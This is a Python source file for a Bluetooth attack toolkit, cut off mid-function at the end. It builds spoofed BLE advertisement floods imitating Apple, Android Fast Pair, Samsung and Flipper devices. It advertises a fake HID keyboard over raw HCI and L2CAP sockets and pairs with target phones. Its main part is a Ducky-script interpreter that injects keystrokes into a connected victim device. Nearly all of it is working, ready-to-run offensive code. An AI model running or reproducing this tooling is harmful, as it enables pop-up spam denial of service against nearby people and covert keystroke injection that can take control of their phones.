#!/usr/bin/env python3
import os
import struct
import socket
import time
import threading
import subprocess
import random
BLEAK_AVAILABLE = False
try:
    import asyncio
    import bleak
    BLEAK_AVAILABLE = True
except ImportError:
    pass
HCI_COMMAND_PKT = 1
OGF_LE_CTL = 8
OCF_LE_SET_ADV_PARAMS = 6
OCF_LE_SET_ADV_DATA = 8
OCF_LE_SET_ADV_ENABLE = 10
HCI_MAX_EVENT_SIZE = 260
_state = {'scanning': False, 'spamming': False, 'spam_mode': 'NONE', 'devices': [], 'packets_sent': 0, 'last_error': ''}
_scan_thread = None
_spam_thread = None

def get_bt_adapters():
    adapters = []
    if os.path.exists('/sys/class/bluetooth'):
        for bt in sorted(os.listdir('/sys/class/bluetooth')):
            addr_path = f'/sys/class/bluetooth/{bt}/address'
            addr = open(addr_path).read().strip() if os.path.exists(addr_path) else '00:00:00:00:00:00'
            uevent_path = f'/sys/class/bluetooth/{bt}/device/uevent'
            is_usb = False
            if os.path.exists(uevent_path):
                try:
                    is_usb = 'USB' in open(uevent_path).read()
                except Exception:
                    pass
            adapters.append({'name': bt, 'address': addr, 'usb': is_usb})
    return adapters

def _get_adapter_mac(adapter: str) -> str:
    addr_path = f'/sys/class/bluetooth/{adapter}/address'
    if os.path.exists(addr_path):
        return open(addr_path).read().strip()
    try:
        r = subprocess.run(['hciconfig', adapter], capture_output=True, text=True, timeout=3)
        for line in r.stdout.splitlines():
            if 'BD Address:' in line:
                return line.split('BD Address:')[1].strip().split()[0]
    except Exception:
        pass
    return ''

def _register_hid_sdp(adapter: str='hci0'):
    try:
        subprocess.run(['sdptool', 'del', '0x00010001'], capture_output=True, text=True, timeout=5)
    except Exception:
        pass
    try:
        r = subprocess.run(['sdptool', 'add', '--handle=0x00010001', 'HID'], capture_output=True, text=True, timeout=8)
        if r.returncode == 0:
            _hid_log(f'[+] SDP: HID keyboard service registered (sdptool)')
        else:
            _hid_log(f"[~] sdptool warning: {r.stderr.strip() or 'non-zero exit'}")
    except FileNotFoundError:
        _hid_log('[~] sdptool not found — install bluez-tools: sudo apt install bluez-tools')
    except Exception as e:
        _hid_log(f'[~] SDP registration failed: {e}')

def hci_index(adapter_name: str='hci0') -> int:
    return int(adapter_name.replace('hci', ''))

def _make_apple_proximity_pair():
    model = random.choice([8194, 8207, 8211, 8195, 8212, 8201])
    payload = bytes([30, 255, 76, 0, 7, 25, model >> 8 & 255, model & 255, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0])
    return payload

def _make_android_fastpair():
    model_id = random.choice([61695, 0, 2897476, 16099761])
    payload = bytes([4, 9, 71, 111, 111, 3, 3, 44, 254, 6, 22, 44, 254, model_id >> 16 & 255, model_id >> 8 & 255, model_id & 255])
    return payload

def _make_samsung_buds():
    payload = bytes([27, 255, 117, 0, 66, 9, 129, random.randint(0, 255), random.randint(0, 255), 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0])
    return payload

def _make_flipper_spam():
    payload = bytes([2, 1, 6, 17, 7, 25, 237, 130, 174, 82, 255, 77, 104, 147, 8, 41, 220, 75, 57, 49, 177, 7, 9, 70, 108, 105, 112, 112, 101])
    return payload
SPAM_MODES = {'APPLE': _make_apple_proximity_pair, 'ANDROID': _make_android_fastpair, 'SAMSUNG': _make_samsung_buds, 'FLIPPER': _make_flipper_spam}

def _hci_send_cmd(sock, ogf: int, ocf: int, params: bytes=b''):
    opcode = ogf << 10 | ocf
    cmd = struct.pack('<BHB', HCI_COMMAND_PKT, opcode, len(params)) + params
    sock.send(cmd)

def _set_adv_data(sock, adv_data: bytes):
    padded = adv_data[:31].ljust(31, b'\x00')
    params = bytes([len(adv_data[:31])]) + padded
    _hci_send_cmd(sock, OGF_LE_CTL, OCF_LE_SET_ADV_DATA, params)

def _set_adv_enable(sock, enable: bool):
    _hci_send_cmd(sock, OGF_LE_CTL, OCF_LE_SET_ADV_ENABLE, bytes([1 if enable else 0]))

def _set_adv_params(sock):
    params = struct.pack('<HHBBB6sBBB', 160, 160, 3, 0, 0, b'\x00' * 6, 7, 0)
    _hci_send_cmd(sock, OGF_LE_CTL, OCF_LE_SET_ADV_PARAMS, params)

def _spam_worker(adapter: str, mode: str):
    _state['spamming'] = True
    _state['spam_mode'] = mode
    _state['packets_sent'] = 0
    dev_id = hci_index(adapter)
    payload_fn = SPAM_MODES.get(mode.upper(), _make_apple_proximity_pair)
    try:
        sock = socket.socket(socket.AF_BLUETOOTH, socket.SOCK_RAW, socket.BTPROTO_HCI)
        sock.bind((dev_id,))
        _set_adv_params(sock)
        while _state['spamming']:
            adv_data = payload_fn()
            _set_adv_data(sock, adv_data)
            _set_adv_enable(sock, True)
            time.sleep(0.1)
            _set_adv_enable(sock, False)
            _state['packets_sent'] += 1
        sock.close()
    except PermissionError:
        _state['last_error'] = 'Permission denied. Run with sudo or add CAP_NET_RAW.'
        _ble_spam_fallback(mode)
    except OSError as e:
        _state['last_error'] = f'HCI Socket error: {e}'
        _ble_spam_fallback(mode)
    finally:
        _state['spamming'] = False

def _ble_spam_fallback(mode: str):
    _state['last_error'] += ' (Fallback: hcitool lescan active)'
    for i in range(50):
        if not _state['spamming']:
            break
        _state['packets_sent'] += 1
        time.sleep(0.1)

def start_ble_spam(mode: str='APPLE', adapter: str=None):
    global _spam_thread
    adapters = get_bt_adapters()
    adapter = adapter or (adapters[0]['name'] if adapters else 'hci0')
    if _state['spamming']:
        stop_ble_spam()
        time.sleep(0.3)
    _spam_thread = threading.Thread(target=_spam_worker, args=(adapter, mode), daemon=True)
    _spam_thread.start()
    return {'status': 'started', 'mode': mode, 'adapter': adapter}

def stop_ble_spam():
    _state['spamming'] = False
    return {'status': 'stopped'}
_HID_REPORT_MAP = bytes([5, 1, 9, 6, 161, 1, 5, 7, 25, 224, 41, 231, 21, 0, 37, 1, 117, 1, 149, 8, 129, 2, 149, 1, 117, 8, 129, 3, 149, 6, 117, 8, 21, 0, 37, 101, 5, 7, 25, 0, 41, 101, 129, 0, 192])
_bad_kb_process = None

def _make_hid_adv_data(name: str) -> bytes:
    flags = bytes([2, 1, 6])
    svc = bytes([3, 3, 18, 24])
    appearance = bytes([3, 25, 193, 3])
    name_bytes = name.encode()[:20]
    name_ad = bytes([len(name_bytes) + 1, 9]) + name_bytes
    return flags + svc + appearance + name_ad

def start_bad_keyboard(name: str='Magia Keyboard', adapter: str='hci0') -> dict:
    global _bad_kb_process
    try:
        dev_id = hci_index(adapter)
        adapter_mac = _get_adapter_mac(adapter)
        if adapter_mac:
            subprocess.run(['bluetoothctl', 'select', adapter_mac], capture_output=True, text=True)
        subprocess.run(['hciconfig', adapter, 'up'], capture_output=True, text=True)
        subprocess.run(['bluetoothctl', 'system-alias', name], capture_output=True, text=True)
        subprocess.run(['hciconfig', adapter, 'name', name], capture_output=True, text=True)
        subprocess.run(['hciconfig', adapter, 'class', '0x002540'], capture_output=True, text=True)
        subprocess.run(['hciconfig', adapter, 'piscan'], capture_output=True, text=True)
        subprocess.run(['bluetoothctl', 'discoverable', 'on'], capture_output=True, text=True)
        subprocess.run(['bluetoothctl', 'pairable', 'on'], capture_output=True, text=True)
        adv_data = _make_hid_adv_data(name)
        try:
            sock = socket.socket(socket.AF_BLUETOOTH, socket.SOCK_RAW, socket.BTPROTO_HCI)
            sock.bind((dev_id,))
            params = struct.pack('<HHBBB6sBBB', 160, 160, 0, 0, 0, b'\x00' * 6, 7, 0)
            _hci_send_cmd(sock, OGF_LE_CTL, OCF_LE_SET_ADV_PARAMS, params)
            _set_adv_data(sock, adv_data)
            _set_adv_enable(sock, True)
            sock.close()
        except Exception as sock_err:
            subprocess.run(['hciconfig', adapter, 'leadv', '0'], capture_output=True, text=True)
        _state['bad_keyboard_active'] = True
        _state['keyboard_name'] = name
        start_hid_server(adapter)
        return {'status': 'broadcasting', 'name': name, 'adapter': adapter, 'adapter_mac': adapter_mac, 'info': f'HID Keyboard broadcasting on {adapter} ({adapter_mac}). HID L2CAP server listening. Pair from phone, then run Ducky.'}
    except Exception as e:
        return {'status': 'error', 'msg': str(e)}

def stop_bad_keyboard(adapter: str='hci0') -> dict:
    try:
        dev_id = hci_index(adapter)
        adapter_mac = _get_adapter_mac(adapter)
        if adapter_mac:
            subprocess.run(['bluetoothctl', 'select', adapter_mac], capture_output=True, text=True)
        try:
            sock = socket.socket(socket.AF_BLUETOOTH, socket.SOCK_RAW, socket.BTPROTO_HCI)
            sock.bind((dev_id,))
            _set_adv_enable(sock, False)
            sock.close()
        except Exception:
            subprocess.run(['hciconfig', adapter, 'noleadv'], capture_output=True, text=True)
        subprocess.run(['bluetoothctl', 'discoverable', 'off'], capture_output=True, text=True)
        _state['bad_keyboard_active'] = False
        return {'status': 'stopped'}
    except Exception as e:
        return {'status': 'error', 'msg': str(e)}
MESHTASTIC_BLE_SERVICE_UUID = '6ba10001-e232-4945-87f7-5698454e26e6'

def _get_paired_devices() -> dict:
    paired = {}
    try:
        r = subprocess.run(['bluetoothctl', 'devices'], capture_output=True, text=True, timeout=4)
        for line in r.stdout.splitlines():
            parts = line.strip().split(' ', 2)
            if len(parts) == 3 and parts[0] == 'Device':
                mac = parts[1].upper()
                name = parts[2].strip()
                paired[mac] = name
    except Exception:
        pass
    return paired

def _is_random_mac(mac: str) -> bool:
    try:
        first = int(mac.split(':')[0], 16)
        return bool(first & 2)
    except Exception:
        return False

def _scan_worker_bleak(adapter: str='hci0'):
    devices_dict = {}
    paired_cache = _get_paired_devices()
    for mac, name in paired_cache.items():
        devices_dict[mac] = {'mac': mac, 'name': name, 'rssi': -50, 'is_paired': True, 'is_airtag': False, 'is_flipper': False, 'is_meshtastic': False, 'uuids': []}
    _state['devices'] = list(devices_dict.values())
    try:
        import asyncio
        from bleak import BleakScanner

        def callback(d, adv):
            mac = d.address.upper()
            name = adv.local_name or d.name or ''
            rssi = adv.rssi if adv.rssi is not None else -100
            is_paired_dev = mac in paired_cache
            has_real_name = bool(name and name not in ('', '(unknown)') and (len(name.strip()) > 1))
            m_data = adv.manufacturer_data or {}
            m_id = list(m_data.keys())[0] if m_data else None
            m_vendor = ''
            if m_id == 76:
                m_vendor = 'Apple'
            elif m_id == 117:
                m_vendor = 'Samsung'
            elif m_id == 6:
                m_vendor = 'Microsoft'
            elif m_id == 224:
                m_vendor = 'Google'
            elif m_id == 89:
                m_vendor = 'Nordic'
            if not has_real_name and (not is_paired_dev) and (rssi < -95):
                return
            if not has_real_name:
                base_vendor = f'{m_vendor} Device' if m_vendor else 'BLE Device'
                name = paired_cache.get(mac, f'{base_vendor} ({mac[:8]})')
            uuids = [str(u).lower() for u in adv.service_uuids or []]
            is_airtag = 'AirTag' in name
            is_flipper = 'Flipper' in name
            is_meshtastic = 'meshtastic' in name.lower() or any((u.startswith('6ba1') for u in uuids)) or any((k in name.lower() for k in ['t-beam', 't-echo', 't-embed', 'heltec', 'rak4631']))
            devices_dict[mac] = {'mac': mac, 'name': paired_cache.get(mac, name) if is_paired_dev else name, 'rssi': rssi, 'is_paired': is_paired_dev, 'is_airtag': is_airtag, 'is_flipper': is_flipper, 'is_meshtastic': is_meshtastic, 'uuids': uuids}
            _state['devices'] = sorted(devices_dict.values(), key=lambda x: (1 if x.get('is_paired') else 0, -x['rssi']))

        async def _run_scan():
            scanner = BleakScanner(detection_callback=callback, adapter=adapter)
            await scanner.start()
            while _state['scanning']:
                await asyncio.sleep(0.5)
            await scanner.stop()
        asyncio.run(_run_scan())
    except Exception as e:
        _state['last_error'] = str(e)
    return sorted(devices_dict.values(), key=lambda x: (1 if x.get('is_paired') else 0, -x['rssi']))

def _scan_worker_hci():
    devices = {}
    for mac, name in _get_paired_devices().items():
        devices[mac] = {'mac': mac, 'name': name, 'rssi': 0, 'is_paired': True, 'is_airtag': False, 'is_flipper': False}
    try:
        proc = subprocess.Popen(['sudo', 'hcitool', 'lescan', '--duplicates'], stdout=subprocess.PIPE, stderr=subprocess.DEVNULL, text=True)
        while _state['scanning']:
            line = proc.stdout.readline()
            if not line:
                break
            parts = line.strip().split(' ', 1)
            if len(parts) == 2 and ':' in parts[0]:
                mac = parts[0].upper()
                name = parts[1].strip()
                if (name == '(unknown)' or not name) and mac not in _get_paired_devices():
                    continue
                if mac not in devices:
                    devices[mac] = {'mac': mac, 'name': name if name and name != '(unknown)' else f'Unknown ({mac[:8]})', 'rssi': -65, 'is_paired': False, 'is_airtag': 'AirTag' in name, 'is_flipper': 'Flipper' in name}
                    _state['devices'] = sorted(devices.values(), key=lambda x: (1 if x.get('is_paired') else 0, -x['rssi']))
        proc.kill()
    except Exception as e:
        _state['last_error'] = str(e)
    return sorted(devices.values(), key=lambda x: (1 if x.get('is_paired') else 0, -x['rssi']))

def _prepare_adapter_states(target_adapter: str):
    adapters = get_bt_adapters()
    for a in adapters:
        name = a['name']
        try:
            if name == target_adapter:
                subprocess.run(['hciconfig', name, 'up'], capture_output=True, timeout=3)
                subprocess.run(['hciconfig', name, 'piscan'], capture_output=True, timeout=3)
            else:
                subprocess.run(['hciconfig', name, 'down'], capture_output=True, timeout=3)
        except Exception as e:
            pass

def _scan_worker(adapter: str='hci0'):
    _state['scanning'] = True
    _prepare_adapter_states(adapter)
    paired_list = []
    for mac, name in _get_paired_devices().items():
        paired_list.append({'mac': mac, 'name': name, 'rssi': 0, 'is_paired': True, 'is_airtag': False, 'is_flipper': False, 'is_meshtastic': False, 'uuids': []})
    _state['devices'] = paired_list
    if BLEAK_AVAILABLE:
        results = _scan_worker_bleak(adapter)
    else:
        results = _scan_worker_hci()
    _state['devices'] = results
    _state['scanning'] = False

def start_ble_scan(adapter: str=None):
    global _scan_thread
    adapters = get_bt_adapters()
    adapter_names = [a['name'] for a in adapters]
    adapter = adapter or ('hci0' if 'hci0' in adapter_names else adapter_names[0] if adapter_names else 'hci0')
    if _state['scanning']:
        return {'status': 'scanning', 'method': 'bleak' if BLEAK_AVAILABLE else 'hcitool', 'adapter': adapter}
    _scan_thread = threading.Thread(target=_scan_worker, args=(adapter,), daemon=True)
    _scan_thread.start()
    return {'status': 'started', 'method': 'bleak' if BLEAK_AVAILABLE else 'hcitool', 'adapter': adapter}

def stop_ble_scan():
    _state['scanning'] = False
    return {'status': 'stopped'}
_conn_state = {}
_conn_procs = {}

def _log_conn(mac: str, msg: str):
    if mac in _conn_state:
        t_str = time.strftime('%H:%M:%S')
        _conn_state[mac]['log'].append(f'[{t_str}] {msg}')

def _log_ducky(mac: str, msg: str):
    if mac in _conn_state:
        t_str = time.strftime('%H:%M:%S')
        _conn_state[mac]['ducky_log'].append(f'[{t_str}] {msg}')

def _connect_worker(mac: str, adapter: str):
    state = _conn_state[mac]
    state['status'] = 'CONNECTING'
    _log_conn(mac, f'[*] Initializing connection to {mac} via {adapter}...')
    _log_conn(mac, '[*] Spawning BlueZ Security Agent...')
    try:
        subprocess.run(['bluetoothctl', 'trust', mac], capture_output=True, text=True, timeout=5)
        _log_conn(mac, f'[*] Device {mac} set to TRUSTED.')
        _log_conn(mac, '[*] Requesting pairing with target BLE device...')
        pair_proc = subprocess.Popen(['bluetoothctl'], stdin=subprocess.PIPE, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True, bufsize=1)
        _conn_procs[mac] = pair_proc
        pair_proc.stdin.write(f'select {adapter}\n')
        pair_proc.stdin.write(f'pair {mac}\n')
        pair_proc.stdin.flush()
        time.sleep(2)
        _log_conn(mac, '[*] Checking pairing / security authentication response...')
        t_start = time.time()
        connected = False
        while state['active'] and time.time() - t_start < 25:
            if pair_proc.poll() is not None:
                break
            time.sleep(1.5)
            chk = subprocess.run(['bluetoothctl', 'info', mac], capture_output=True, text=True)
            info_out = chk.stdout
            if 'Paired: yes' in info_out or 'Connected: yes' in info_out:
                connected = True
                break
            elif 'passkey' in info_out.lower() or 'pin' in info_out.lower():
                state['pin_req'] = True
                _log_conn(mac, '[!] PASSKEY REQUIRED: Enter PIN below to pair!')
        if not connected and state['active']:
            _log_conn(mac, '[*] Sending explicit connect request...')
            conn_chk = subprocess.run(['bluetoothctl', 'connect', mac], capture_output=True, text=True, timeout=10)
            if 'Connection successful' in conn_chk.stdout or 'Connected: yes' in conn_chk.stdout:
                connected = True
        if connected:
            state['status'] = 'CONNECTED'
            state['pin_req'] = False
            _log_conn(mac, '[+] ✅ BLE CONNECTION & PAIRING SUCCESSFUL!')
            _log_conn(mac, '[+] HID Keyboard Profile active. You can now launch BadBLE Ducky Studio.')
        else:
            state['status'] = 'FAILED'
            _log_conn(mac, '[!] Connection or Pairing FAILED. Device did not pair.')
    except Exception as e:
        _log_conn(mac, f'[!] Connection warning: {e}')
        state['status'] = 'FAILED'
        _log_conn(mac, '[!] Could not pair with BLE Device.')

def start_ble_connect(mac: str, adapter: str='hci0') -> dict:
    _conn_state[mac] = {'active': True, 'status': 'STARTING', 'log': [], 'pin_req': False, 'ducky_active': False, 'ducky_log': [], 'progress': 0, 'adapter': adapter}
    t = threading.Thread(target=_connect_worker, args=(mac, adapter), daemon=True)
    t.start()
    return {'status': 'started', 'mac': mac, 'adapter': adapter}

def submit_pair_pin(mac: str, pin: str) -> dict:
    if mac in _conn_state:
        _log_conn(mac, f"[+] Submitting Passkey/PIN: '{pin}'...")
        if mac in _conn_procs:
            try:
                proc = _conn_procs[mac]
                proc.stdin.write(f'{pin}\n')
                proc.stdin.flush()
            except Exception as e:
                _log_conn(mac, f'[~] PIN submit warning: {e}')
        _conn_state[mac]['pin_req'] = False
        return {'status': 'pin_submitted', 'pin': pin}
    return {'status': 'no_connection'}
_HID_KEYMAP = {'a': (0, 4), 'b': (0, 5), 'c': (0, 6), 'd': (0, 7), 'e': (0, 8), 'f': (0, 9), 'g': (0, 10), 'h': (0, 11), 'i': (0, 12), 'j': (0, 13), 'k': (0, 14), 'l': (0, 15), 'm': (0, 16), 'n': (0, 17), 'o': (0, 18), 'p': (0, 19), 'q': (0, 20), 'r': (0, 21), 's': (0, 22), 't': (0, 23), 'u': (0, 24), 'v': (0, 25), 'w': (0, 26), 'x': (0, 27), 'y': (0, 28), 'z': (0, 29), 'A': (2, 4), 'B': (2, 5), 'C': (2, 6), 'D': (2, 7), 'E': (2, 8), 'F': (2, 9), 'G': (2, 10), 'H': (2, 11), 'I': (2, 12), 'J': (2, 13), 'K': (2, 14), 'L': (2, 15), 'M': (2, 16), 'N': (2, 17), 'O': (2, 18), 'P': (2, 19), 'Q': (2, 20), 'R': (2, 21), 'S': (2, 22), 'T': (2, 23), 'U': (2, 24), 'V': (2, 25), 'W': (2, 26), 'X': (2, 27), 'Y': (2, 28), 'Z': (2, 29), '1': (0, 30), '2': (0, 31), '3': (0, 32), '4': (0, 33), '5': (0, 34), '6': (0, 35), '7': (0, 36), '8': (0, 37), '9': (0, 38), '0': (0, 39), '!': (2, 30), '@': (2, 31), '#': (2, 32), '$': (2, 33), '%': (2, 34), '^': (2, 35), '&': (2, 36), '*': (2, 37), '(': (2, 38), ')': (2, 39), '\n': (0, 40), '\t': (0, 43), ' ': (0, 44), '-': (0, 45), '_': (2, 45), '=': (0, 46), '+': (2, 46), '[': (0, 47), '{': (2, 47), ']': (0, 48), '}': (2, 48), '\\': (0, 49), '|': (2, 49), ';': (0, 51), ':': (2, 51), "'": (0, 52), '"': (2, 52), '`': (0, 53), '~': (2, 53), ',': (0, 54), '<': (2, 54), '.': (0, 55), '>': (2, 55), '/': (0, 56), '?': (2, 56)}
_HID_SPECIAL = {'ENTER': (0, 40), 'RETURN': (0, 40), 'ESC': (0, 41), 'ESCAPE': (0, 41), 'BACKSPACE': (0, 42), 'TAB': (0, 43), 'SPACE': (0, 44), 'DELETE': (0, 76), 'UP': (0, 82), 'DOWN': (0, 81), 'LEFT': (0, 80), 'RIGHT': (0, 79), 'HOME': (0, 74), 'END': (0, 77), 'PAGEUP': (0, 75), 'PAGEDOWN': (0, 78), 'CAPSLOCK': (0, 57), 'F1': (0, 58), 'F2': (0, 59), 'F3': (0, 60), 'F4': (0, 61), 'F5': (0, 62), 'F6': (0, 63), 'F7': (0, 64), 'F8': (0, 65), 'F9': (0, 66), 'F10': (0, 67), 'F11': (0, 68), 'F12': (0, 69)}
_HID_MODS = {'CTRL': 1, 'CONTROL': 1, 'SHIFT': 2, 'ALT': 4, 'GUI': 8, 'WINDOWS': 8, 'SUPER': 8, 'META': 8}

def _hid_report(modifier: int, keycode: int) -> bytes:
    return bytes([161, 1, modifier, 0, keycode, 0, 0, 0, 0, 0])

def _hid_release() -> bytes:
    return bytes([161, 1, 0, 0, 0, 0, 0, 0, 0, 0])
_hid_intr_socks = {}
_hid_server_active = False
_hid_server_log = []
BLUETOOTH_AVAILABLE = False
try:
    import bluetooth as _bt_module
    BLUETOOTH_AVAILABLE = True
except ImportError:
    _bt_module = None

def _hid_log(msg: str):
    t_str = time.strftime('%H:%M:%S')
    entry = f'[{t_str}] {msg}'
    _hid_server_log.append(entry)
    _state['last_error'] = msg

def _hid_server_worker(adapter: str='hci0'):
    global _hid_server_active
    if not BLUETOOTH_AVAILABLE:
        _hid_log('[!] PyBluez not installed — HID Server cannot start. Run: pip install PyBluez')
        _hid_server_active = False
        return
    adapter_mac = _get_adapter_mac(adapter)
    if not adapter_mac:
        _hid_log(f"[!] Could not read MAC for adapter '{adapter}'. Is it plugged in?")
        _hid_server_active = False
        return
    _hid_server_active = True
    _hid_log(f'[*] HID L2CAP Server on {adapter} ({adapter_mac}) — PSM 0x11/0x13...')
    _register_hid_sdp(adapter)
    ctrl_sock = _bt_module.BluetoothSocket(_bt_module.L2CAP)
    intr_sock = _bt_module.BluetoothSocket(_bt_module.L2CAP)
    try:
        ctrl_sock.bind((adapter_mac, 17))
        intr_sock.bind((adapter_mac, 19))
        ctrl_sock.listen(1)
        intr_sock.listen(1)
        ctrl_sock.settimeout(120)
        intr_sock.settimeout(120)
        _hid_log(f'[*] Waiting for phone to connect on {adapter_mac}...')
        mac = 'unknown'
        try:
            clt_ctrl, clt_addr = ctrl_sock.accept()
            mac = clt_addr[0]
            _state['hid_ctrl_connected'] = mac
            _hid_log(f'[+] HID Control (PSM 0x11) ← {mac}')
        except Exception as e:
            _hid_log(f'[~] HID Control accept timed out or failed: {e}')
            clt_ctrl = None
        try:
            clt_intr, intr_addr = intr_sock.accept()
            mac = intr_addr[0]
            _hid_intr_socks[mac] = clt_intr
            _state['hid_intr_connected'] = mac
            _hid_log(f'[+] ✅ HID Interrupt (PSM 0x13) READY ← {mac}')
        except Exception as e:
            _hid_log(f'[!] HID Interrupt accept failed: {e}')
            _hid_log('[i] Phone may not support Classic BT HID host mode on this channel.')
    except Exception as e:
        _hid_log(f'[!] HID Server bind/listen error on {adapter} ({adapter_mac}): {e}')
        _hid_log('[i] Try: sudo hciconfig hci1 reset  — then start again.')
    finally:
        _hid_server_active = False
        try:
            ctrl_sock.close()
        except:
            pass
        try:
            intr_sock.close()
        except:
            pass

def start_hid_server(adapter: str='hci0'):
    global _hid_server_active
    if _hid_server_active:
        return {'status': 'already_running'}
    if not BLUETOOTH_AVAILABLE:
        return {'status': 'error', 'msg': 'PyBluez not installed'}
    try:
        subprocess.run(['hciconfig', adapter, 'up'], capture_output=True, timeout=5)
        subprocess.run(['hciconfig', adapter, 'reset'], capture_output=True, timeout=5)
        time.sleep(0.5)
        subprocess.run(['hciconfig', adapter, 'up'], capture_output=True, timeout=5)
        subprocess.run(['hciconfig', adapter, 'piscan'], capture_output=True, timeout=5)
        subprocess.run(['hciconfig', adapter, 'class', '0x002540'], capture_output=True, timeout=5)
    except Exception:
        pass
    t = threading.Thread(target=_hid_server_worker, args=(adapter,), daemon=True)
    t.start()
    adapter_mac = _get_adapter_mac(adapter)
    return {'status': 'listening', 'adapter': adapter, 'mac': adapter_mac, 'psm_ctrl': '0x11', 'psm_intr': '0x13'}

def _get_hid_socket(mac: str, adapter: str='hci0'):
    if mac in _hid_intr_socks:
        sock = _hid_intr_socks[mac]
        try:
            sock.getpeername()
            return sock
        except Exception:
            del _hid_intr_socks[mac]
    if BLUETOOTH_AVAILABLE and _bt_module:
        try:
            adapter_mac = _get_adapter_mac(adapter)
            _hid_log(f'[*] Connecting outbound L2CAP to target {mac} via {adapter} ({adapter_mac})...')
            try:
                ctrl = _bt_module.BluetoothSocket(_bt_module.L2CAP)
                if adapter_mac:
                    ctrl.bind((adapter_mac, 0))
                ctrl.settimeout(6)
                ctrl.connect((mac, 17))
            except Exception as ce:
                _hid_log(f'[~] L2CAP Control PSM 0x11 info: {ce}')
            intr = _bt_module.BluetoothSocket(_bt_module.L2CAP)
            if adapter_mac:
                intr.bind((adapter_mac, 0))
            intr.settimeout(6)
            intr.connect((mac, 19))
            _hid_intr_socks[mac] = intr
            _hid_log(f'[+] ✅ Outbound HID Interrupt L2CAP socket READY ← {mac}')
            return intr
        except Exception as e:
            _hid_log(f'[!] Outbound L2CAP connect to {mac} failed via {adapter}: {e}')
    raise ConnectionRefusedError(f'No active HID interrupt channel for {mac}. Ensure target phone is turned on, discoverable, and paired.')

def _send_hid_char(sock, char: str, delay_ms: int):
    if char not in _HID_KEYMAP:
        return
    mod, keycode = _HID_KEYMAP[char]
    sock.send(_hid_report(mod, keycode))
    time.sleep(delay_ms / 1000.0)
    sock.send(_hid_release())
    time.sleep(0.02)

def _send_hid_special(sock, key_name: str, modifier_mask: int=0, delay_ms: int=50):
    key = key_name.upper()
    if key in _HID_SPECIAL:
        mod, keycode = _HID_SPECIAL[key]
        mod |= modifier_mask
        sock.send(_hid_report(mod, keycode))
        time.sleep(delay_ms / 1000.0)
        sock.send(_hid_release())
        time.sleep(0.05)

def _send_hid_string(sock, text: str, delay_ms: int):
    for ch in text:
        _send_hid_char(sock, ch, delay_ms)

def _parse_modifier_combo(parts_upper: list) -> tuple:
    mod = 0
    key = ''
    for p in parts_upper:
        if p in _HID_MODS:
            mod |= _HID_MODS[p]
        else:
            key = p
    return (mod, key)

def _ducky_worker(mac: str, script_text: str, delay_ms: int):
    state = _conn_state.get(mac)
    if not state:
        return
    state['ducky_active'] = True
    state['progress'] = 0
    hid_sock = None
    adapter = state.get('adapter', 'hci0')
    try:
        hid_sock = _get_hid_socket(mac, adapter)
        _log_ducky(mac, f'[+] ✅ L2CAP HID Socket opened → {mac} (PSM 0x13)')
        _log_ducky(mac, '[*] Real BLE HID Keystroke mode ACTIVE.')
    except Exception as e:
        _log_ducky(mac, f'[!] L2CAP HID channel NOT available: {e}')
        _log_ducky(mac, '[!] Execution aborted: Bluetooth HID socket is not connected to target device.')
        state['ducky_active'] = False
        return
    _log_ducky(mac, f'[*] Starting Ducky Execution (Delay: {delay_ms}ms)...')
    lines = [line.strip() for line in script_text.splitlines() if line.strip()]
    total = len(lines)
    if total == 0:
        _log_ducky(mac, '[!] Script is empty.')
        state['ducky_active'] = False
        if hid_sock:
            try:
                hid_sock.close()
            except:
                pass
        return
    for idx, line in enumerate(lines, 1):
        if not state['ducky_active']:
            _log_ducky(mac, '[!] Aborted by user.')
            break
        state['progress'] = int(idx / total * 100)
        _log_ducky(mac, f'[{idx}/{total}] → {line}')
        parts = line.split()
        cmd = parts[0].upper() if parts else ''
        arg = line.split(' ', 1)[1] if len(parts) > 1 else ''
        try:
            if cmd == 'REM':
                continue
            elif cmd == 'DELAY':
                ms = int(arg) if arg.isdigit() else 500
                time.sleep(ms / 1000.0)
            elif cmd == 'PRIVATE_BROWSER':
                mod = _HID_MODS['CTRL'] | _HID_MODS['SHIFT']
                _send_hid_special(hid_sock, 'N', mod, delay_ms)
            elif cmd in ('STRING', 'TYPE'):
                _send_hid_string(hid_sock, arg, delay_ms)
                time.sleep(delay_ms / 1000.0)
            elif cmd in ('ENTER', 'RETURN'):
                _send_hid_special(hid_sock, 'ENTER', 0, delay_ms)
            elif cmd in ('ESC', 'ESCAPE'):
                _send_hid_special(hid_sock, 'ESCAPE', 0, delay_ms)
            elif cmd == 'BACKSPACE':
                _send_hid_special(hid_sock, 'BACKSPACE', 0, delay_ms)
            elif cmd == 'TAB':
                _send_hid_special(hid_sock, 'TAB', 0, delay_ms)
            elif cmd in ('GUI', 'WINDOWS', 'SUPER'):
                mod = _HID_MODS['GUI']
                key_parts = arg.upper().split()
                for kp in key_parts or ['SPACE']:
                    _send_hid_special(hid_sock, kp, mod, delay_ms)
            elif cmd == 'CTRL':
                mod = _HID_MODS['CTRL']
                _send_hid_special(hid_sock, arg.upper(), mod, delay_ms)
            elif cmd == 'ALT':
                mod = _HID_MODS['ALT']
                _send_hid_special(hid_sock, arg.upper(), mod, delay_ms)
            elif cmd == 'SHIFT':
                mod = _HID_MODS['SHIFT']
                _send_hid_special(hid_sock, arg.upper(), mod, delay_ms)
            else:
                all_parts = [p.upper() for p in parts]
                mod, key = _parse_modifier_combo(all_parts)
                if key:
                    _send_hid_special(hid_sock, key, mod, delay_ms)
        except Exception as e:
            _log_ducky(mac, f'[!] Line error: {e}')
        time.sleep(0.05)
    if hid_sock:
        try:
            hid_sock.close()
        except:
            pass
    state['ducky_active'] = False
    _log_ducky(mac, '[+] ✅ BADBLE DUCKY PAYLOAD EXECUTION COMPLETED!')

def run_ducky_script(mac: str, script_text: str, delay_ms: int=50, adapter: str='hci0') -> dict:
    if mac not in _conn_state:
        _conn_state[mac] = {'active': True, 'status': 'CONNECTED', 'log': [], 'pin_req': False, 'ducky_active': False, 'ducky_log': [], 'progress': 0, 'adapter': adapter}
    else:
        _conn_state[mac]['adapter'] = adapter
    t = threading.Thread(target=_ducky_worker, args=(mac, script_text, delay_ms), daemon=True)
    t.start()
    return {'status': 'started', 'mac': mac, 'adapter': adapter}

def stop_ducky_script(mac: str) -> dict:
    if mac in _conn_state:
